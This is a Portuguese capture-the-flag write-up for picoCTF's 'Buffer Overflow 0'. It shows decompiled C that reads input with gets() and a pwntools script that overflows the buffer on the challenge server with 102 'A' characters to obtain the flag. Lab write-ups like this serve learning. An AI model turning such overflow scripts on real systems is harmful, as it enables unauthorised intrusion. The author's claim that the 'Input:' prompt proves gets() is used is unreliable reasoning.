# Write-up: Buffer Overflow 0 (picoCTF)

## Introdução

Este é o write-up do desafio de pwn **Buffer Overflow 0**, disponível na academy do picoCTF.

## Análise com o Ghidra

O primeiro passo foi abrir o binário no Ghidra, onde encontrei o seguinte trecho na função `main`:

```c
char local_7c [100];
__gid_t local_18;
FILE *local_14;
undefined1 *local_10;

local_10 = &param_1;
local_14 = fopen("flag.txt","r");
if (local_14 == (FILE *)0x0) {
  printf("%s %s","Please create 'flag.txt' in this directory with your","own debugging flag.\n");
  /* WARNING: Subroutine does not return */
  exit(0);
}
fgets(flag,0x40,local_14);
signal(0xb,sigsegv_handler);
local_18 = getegid();
setresgid(local_18,local_18,local_18);
printf("Input: ");
fflush(_stdout);
gets(local_7c);
vuln(local_7c);
puts("The program will exit now");
return 0;
```

## Testando localmente

Para verificar se a entrada do programa usava `fgets` ou `gets`, dei permissão de execução ao binário `vuln` e o executei no terminal. Como a mensagem "Input:" apareceu na tela, confirmei que a função usada era `gets()` — uma função que não limita o tamanho da entrada, o que caracteriza a vulnerabilidade de buffer overflow.

## Script de exploração

Com a vulnerabilidade confirmada, escrevi o seguinte script em Python usando a biblioteca pwntools:

```python
#!/usr/bin/env python3
from pwn import *

p = remote('chatelaine.cylabacademy.net', 35071)  # executa a conexão remota com o binário

payload = ""
for i in range(102):
    payload += "A"  # loop para estourar o limite de entrada concedido pelo programa

p.sendline(payload)  # envia os dados da variável para a entrada do programa

print(p.recvall().decode())  # recvall lê e exibe todos os bytes retornados pelo programa e decode apenas deixa eles em formado ASCII 
```

## Execução e resultado

Executei o script com Python 3 e obtive a flag. (O endereço IP e a porta utilizados foram gerados aleatoriamente pela plataforma.)
